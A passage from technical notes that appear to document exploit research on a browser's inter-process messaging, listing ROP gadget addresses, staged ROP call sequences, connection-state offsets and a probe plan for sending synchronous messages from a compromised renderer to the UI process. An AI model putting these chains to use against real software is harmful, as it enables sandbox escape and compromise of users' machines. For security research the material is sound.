  (`pop_rdi`, `S+0x30`, `0xcc0a7`) before the normal `0x70b850` call.
* If `conn+0x61 != 0`, `0x70b850` overrides the timeout back to `+inf`
  (`0x70ba38`). Preflight it.
* Preflight: `conn+0x21 == 1`, `conn+0x10 != 0`, `conn+0xe9 == 1`,
  `conn+0xb0 == 0` (send lock free). If `conn+0xe9 != 1`, expect status `0xb`.
* The reply Decoder is owned by the caller on success; free it with
  `0x710a70`+`0xd6260`. A leak is harmless for a one-shot probe.

### 7.3 Raw fd fallback

If the API path is unusable, the raw 0x6a3 frame in §6 can be written to fd 3/6
for a fire-and-forget async message. It is **not** a sync solution:

* no waiter -> the reply is unmatched;
* the 32-byte image is the Encoder message, but the connection's socket layer may
  add an outer length/framing record (not verified);
* fd 3/6 are `SOCK_STREAM`, so a partial/desynchronized write can break the
  connection permanently.

For a controlled test, write the 32-byte 0x6a3 frame once and do not expect a
reply. Do not use a raw 0x9a0 frame.

---

## 8. Probe strategy

### Probe S0 — one-call sync round-trip (lowest risk, first)

One ROP round, last round of the process:

```
rdi = WebPage*
rsi = S+0x40 (String "ping")
rdx = 0        (null UserData)
rcx = S+0x10   (replyOut)
call 0x914810
```

Then read `*(u64*)(S+0x10)`:

* non-zero -> a UserData reply arrived. Dump it (the object is a refcounted
  UserData; do not assume it is a string) and optionally decode its payload.
* zero -> either the UI returned null or the send failed. Move to S1 to
  distinguish.

This is the smallest sequence and needs no xmm0 gadget, no explicit encoder,
and no explicit reply decode.

### Probe S1 — explicit status + raw reply bytes

Use the §7.2 staged sequence with a **finite** timeout (5.0 s), one sync send in
the final round:

```
R0  malloc(0x240) -> enc
R1  0x70b190(S+0x00, conn, 0x9a0, pageID, S+0x08)
R2  0x708330(enc, S+0x40)          ; "ping"
R3  0x71ad10(S+0x48, enc)          ; null UserData
R4  0x710f30(enc)                  ; optional
R5  raw: pop_rdi S+0x30; 0xcc0a7; then 0x70b850(S+0x10,conn,syncID,S+0x00,2)
R6  read status/decoder; dump [pos,end)
```

Outcomes:

* `status==0` + `dec!=0`: the sync path works. Dump the reply body. If the body
  is a null UserData (`00 00 00 00`), the name has no handler or the handler
  returned null; try a different message name.
* `status==4`: timeout. The UI never replied -> malformed body, wrong name, or
  the UIProcess is wedged. Do not retry in the same process.
* `status==0xb`: connection not in sync-capable state (`conn+0xe9 != 1`).
* No result at all (ROP did not return): the wait blocked past the stage
  watchdog, or the ROP ran on the IPC thread. Move the send to a helper thread
  or use a finite timeout.

### Probe S2 — name sweep (only if S1 status==0 but empty)

Try `"ping"`, a null String, and a small set of likely app-registered handler
names. Each is a separate process. A non-null reply body is the readable result.
Do not sweep with `+inf`.

### Ordering / helper-thread rule

* Keep the sync send in the **last** round: `0x70b850` blocks the main thread, so
  no further stack capture/pivot can run until it returns.
* If the ROP is triggered from an IPC handler on the IPC thread, do not call
  `0x70b850` there: it self-deadlocks. Post a WorkQueue task / helper thread that
  does the sync send, or use the async frame path.
* If the ROP is on the main thread, blocking is acceptable; the IPC thread
  delivers the reply.

---

## 9. Proven vs inferred

Proven by bytes / hardware dump:

* Encoder layout: wire buffer at `enc+0x10`, header
  `u8 flags, u8 rsv, u16 name, u32 zero, u64 destID`, cursor `enc+0x220`,
  capacity `enc+0x228`, attachments at `enc+0x230/0x238`.
* Run-1472 frame: start `enc+0x10`, length `0x20`, header `00 00 a3 06 ...`,
  body `String("ping") + null UserData`, end `enc+0x30`, heap after.
* `0x70b190` semantics (malloc 0x240, ctor, global sync counter, 8-byte body
  prefix, return outEnc**; `rsi=conn` unused).
* `0x70b850` result struct `{Decoder*, u8 status}`, the internal
  `0x100000002` send, the timeout in xmm0, the status codes.
* `0x70b210` non-wake path returns 0 at `0x70b783`; bit32 forces the wake;
  `0x7144d0` passes flags 0.
* 0x9a0 dispatch: class 0x8a, sync dispatcher `0x5187b0`, case `0x519597`,
  String decode `0x708410`, UserData decode `0x71ad50`, null-UserData branch
  `0x51d303`, reply thunk `0x40c880 -> 0x794e10`.
* `0x914810` is the generated 0x9a0 sender: hardcodes 0x9a0, calls `0x710f30`,
  `0x708330`, `0x71ad10`, `0x70b850` with `+inf` and `r8=2`, decodes the reply
  with `0x8853e0`.
* Gadget `0xcc0a7: vmovsd xmm0,[rdi]; ret` (and `0x1280ea`).

Inferred (not fully proven statically):

* The connection layer consumes the 8-byte sync ID before invoking a handler
  (strongly implied by the generated sender and by the String decoder reading
  the current position).
* The reply Decoder body excludes the sync ID.
* The exact meaning of `conn+0x5c`, `conn+0xe9`, `conn+0x61`, and wire flag bits
  beyond the setters listed above.
* The 0x6a3 `options=1` UI wedge is because class 0x8f has no sync dispatcher;
  this is the best-supported explanation, not a traced execution.
* The outer socket framing of the raw frames (length prefix or not) is not
  verified; do not raw-write for sync.
* The measured "options=0/flags=0 did not return" cause is one of §4's three
  possibilities; the static non-wake path itself returns.
